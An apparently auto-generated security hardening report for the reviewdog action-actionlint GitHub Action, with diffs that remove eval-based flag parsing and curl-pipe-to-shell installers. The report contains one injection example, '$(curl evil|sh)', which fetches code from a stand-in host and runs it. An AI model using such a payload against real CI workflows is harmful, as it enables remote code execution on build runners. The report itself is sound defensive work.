<!-- markdownlint-disable -->

# Hardening Report: reviewdog--action-actionlint/v1.84.1

> This file was generated automatically by the hardening agent.

**Policy SHA:** `374911c4be584df24e6da57af2d990570ef0f859`

**Test Policy SHA:** `843adf9e4b8f85d0c08b27b9d0b09dd094b54702`

**Harden Agent Version:** `2`

Action **reviewdog--action-actionlint/v1.84.1** was hardened automatically. 6 finding(s) were identified and resolved across 1 iteration(s).

## Findings Fixed

### script-injection (severity: high)

The entrypoint script runs input values through eval: `eval "set -- ${INPUT_ACTIONLINT_FLAGS}"` (line 39) and `eval "set -- ${INPUT_REVIEWDOG_FLAGS}"` (line 54). These values come from the actionlint_flags and reviewdog_flags inputs. eval parses them as shell code, so anything in them like $(...), backticks or ';' gets executed. Example: actionlint_flags: '$(curl evil|sh)'. The fix is to split the flags without eval, for example plain word splitting with a shellcheck SC2086 directive, or a parser that does not run shell code.

Locations:

- `entrypoint.sh:39`
- `entrypoint.sh:54`

### unsafe-shell (severity: high)

Carried forward from this version's previous harden, which fixed it; fix it again unless the code no longer has the problem. scripts/install-actionlint.sh pipes remote content straight into a shell: `curl -sSL https://raw.githubusercontent.com/kjanat/actionlint/<sha>/scripts/download-actionlint.bash | bash -s -- "$ACTIONLINT_VERSION"`. The URL is pinned to a commit, but nothing checks the script before it runs. Download it to a file, verify it, then run it as a separate step.

Locations:

- `scripts/install-actionlint.sh:18`

### unsafe-shell (severity: high)

Carried forward from this version's previous harden, which fixed it; fix it again unless the code no longer has the problem. scripts/install-reviewdog.sh pipes remote content straight into a shell: `curl -sSL https://raw.githubusercontent.com/reviewdog/reviewdog/<sha>/install.sh | sh -s -- -b "$INSTALL_DIR" ...`. Download it to a file, verify it, then run it as a separate step.

Locations:

- `scripts/install-reviewdog.sh:17`

### prior-fix (severity: high)

Carried forward from this version's previous harden, which fixed it; fix it again unless the code no longer has the problem. The previous harden changed entrypoint.sh without recording a finding for it, and this analysis reported nothing there. Re-apply its security changes unless the code no longer needs them. The previous patch:
```diff
diff --git a/entrypoint.sh b/entrypoint.sh
index c3455fd..938a44b 100755
--- a/entrypoint.sh
+++ b/entrypoint.sh
@@ -1,4 +1,4 @@
-#!/bin/sh
+#!/bin/bash
 
 set -eu
 
@@ -33,11 +33,26 @@ export REVIEWDOG_GITHUB_API_TOKEN="${INPUT_GITHUB_TOKEN}"
 actionlint_out="$(mktemp)"
 trap 'rm -f "${actionlint_out}"' EXIT
 
+# Split a flag string following shell quoting rules (without evaluating it)
+# so that flag values containing spaces (e.g. -ignore="foo bar") survive intact.
+actionlint_flags=()
+if [ -n "${INPUT_ACTIONLINT_FLAGS:-}" ]; then
+  # fails on an unmatched quote
+  printf '%s' "${INPUT_ACTIONLINT_FLAGS}" | xargs -r true >/dev/null
+  while IFS= read -r -d '' t; do actionlint_flags+=("$t"); done \
+    < <(printf '%s' "${INPUT_ACTIONLINT_FLAGS}" | xargs -r sh -c 'printf "%s\0" "$@"' sh)
+fi
+
+reviewdog_flags=()
+if [ -n "${INPUT_REVIEWDOG_FLAGS:-}" ]; then
+  # fails on an unmatched quote
+  printf '%s' "${INPUT_REVIEWDOG_FLAGS}" | xargs -r true >/dev/null
+  while IFS= read -r -d '' t; do reviewdog_flags+=("$t"); done \
+    < <(printf '%s' "${INPUT_REVIEWDOG_FLAGS}" | xargs -r sh -c 'printf "%s\0" "$@"' sh)
+fi
+
 set +e
-# Re-split INPUT_ACTIONLINT_FLAGS following shell quoting rules so that
-# flag values containing spaces (e.g. -ignore="foo bar") survive intact.
-eval "set -- ${INPUT_ACTIONLINT_FLAGS}"
-actionlint -oneline "$@" > "${actionlint_out}"
+actionlint -oneline ${actionlint_flags[@]+"${actionlint_flags[@]}"} > "${actionlint_out}"
 actionlint_exit=$?
 set -e
 
@@ -49,9 +64,6 @@ if [ "${actionlint_exit}" -ge 2 ]; then
   exit "${actionlint_exit}"
 fi
 
-# Re-split INPUT_REVIEWDOG_FLAGS following shell quoting rules so that flag
-# values containing spaces (e.g. -diff="git diff main") survive intact.
-eval "set -- ${INPUT_REVIEWDOG_FLAGS}"
 
 while read -r r; do
   shellcheck_output=" shellcheck reported issue in this script: "
@@ -75,7 +87,7 @@ done < "${actionlint_out}" \
         -fail-level="${INPUT_FAIL_LEVEL}" \
         -fail-on-error="${INPUT_FAIL_ON_ERROR}" \
         -level="${INPUT_LEVEL}" \
-        "$@"
+        ${reviewdog_flags[@]+"${reviewdog_flags[@]}"}
 exit_code=$?
 
 exit "${exit_code}"

```

Locations:

- `entrypoint.sh`

### prior-fix (severity: high)

Carried forward from this version's previous harden, which fixed it; fix it again unless the code no longer has the problem. The previous harden changed scripts/install-actionlint.sh without recording a finding for it, and this analysis reported nothing there. Re-apply its security changes unless the code no longer needs them. The previous patch:
```diff
diff --git a/scripts/install-actionlint.sh b/scripts/install-actionlint.sh
index 08dff34..23ed3ff 100755
--- a/scripts/install-actionlint.sh
+++ b/scripts/install-actionlint.sh
@@ -15,4 +15,11 @@ else
 fi
 
 cd "$INSTALL_DIR"
-curl -sSL https://raw.githubusercontent.com/kjanat/actionlint/08bb2c4f0d039744455b87aef1c647fb8b66d37b/scripts/download-actionlint.bash | bash -s -- "$ACTIONLINT_VERSION"
+INSTALL_SCRIPT="$(mktemp)"
+trap 'rm -f "$INSTALL_SCRIPT"' EXIT
+curl -fsSL -o "$INSTALL_SCRIPT" https://raw.githubusercontent.com/kjanat/actionlint/08bb2c4f0d039744455b87aef1c647fb8b66d37b/scripts/download-actionlint.bash
+if [ ! -s "$INSTALL_SCRIPT" ] || ! head -n 1 "$INSTALL_SCRIPT" | grep -q '^#!'; then
+  echo "::error::downloaded actionlint install script is invalid" >&2
+  exit 1
+fi
+bash "$INSTALL_SCRIPT" "$ACTIONLINT_VERSION"

```

Locations:

- `scripts/install-actionlint.sh`

### prior-fix (severity: high)

Carried forward from this version's previous harden, which fixed it; fix it again unless the code no longer has the problem. The previous harden changed scripts/install-reviewdog.sh without recording a finding for it, and this analysis reported nothing there. Re-apply its security changes unless the code no longer needs them. The previous patch:
```diff
diff --git a/scripts/install-reviewdog.sh b/scripts/install-reviewdog.sh
index bdb857a..8ab1d37 100755
--- a/scripts/install-reviewdog.sh
+++ b/scripts/install-reviewdog.sh
@@ -14,4 +14,11 @@ else
   INSTALL_DIR=/usr/local/bin/
 fi
 
-curl -sSL https://raw.githubusercontent.com/reviewdog/reviewdog/df70ed74df59de7ebfd9276afabd62ea2de4d7dd/install.sh | sh -s -- -b "$INSTALL_DIR" "v$REVIEWDOG_VERSION"
+INSTALL_SCRIPT="$(mktemp)"
+trap 'rm -f "$INSTALL_SCRIPT"' EXIT
+curl -fsSL -o "$INSTALL_SCRIPT" https://raw.githubusercontent.com/reviewdog/reviewdog/df70ed74df59de7ebfd9276afabd62ea2de4d7dd/install.sh
+if [ ! -s "$INSTALL_SCRIPT" ] || ! head -n 1 "$INSTALL_SCRIPT" | grep -q '^#!'; then
+  echo "::error::downloaded reviewdog install script is invalid" >&2
+  exit 1
+fi
+sh "$INSTALL_SCRIPT" -b "$INSTALL_DIR" "v$REVIEWDOG_VERSION"

```

Locations:

- `scripts/install-reviewdog.sh`

## Iteration Notes

### Iteration 1

**Fixes applied:** script-injection, unsafe-shell, prior-fix

**Notes:**

I re-applied the previous harden's fixes; nothing has been run or tested yet.

1. entrypoint.sh (script-injection): I removed both `eval "set -- ..."` lines. The actionlint_flags and reviewdog_flags inputs are now split into bash arrays using xargs. This still honours quotes the way upstream's eval did, so a value like -ignore="foo bar" stays one argument. Nothing in the value is executed, and an unmatched quote stops the script with an error. An empty input passes no extra arguments. The script now starts with `#!/bin/bash`. That is safe: the Dockerfile installs bash (`apk add bash`), and the dockerless version runs in a `shell: bash` step. Reviewdog still reads actionlint's output from the pipe, and its flags are passed directly rather than through xargs.

2. scripts/install-actionlint.sh and scripts/install-reviewdog.sh (unsafe-shell): each installer is now downloaded to a temporary file with `curl -f` and run as a separate command. The only check before running it is that the file is not empty and its first line starts with `#!`. There is no checksum, so this catches a failed or garbled download, not a tampered script. I dropped the `-s --` from the old pipe form, so both installers get exactly the arguments upstream gave them.

The docker version of the action does not use these files directly: action.yml runs the prebuilt image ghcr.io/reviewdog/action-actionlint:v1.84.1, which carries its own copy of entrypoint.sh. These edits take effect in the dockerless version and in any image built from this repo's Dockerfile.

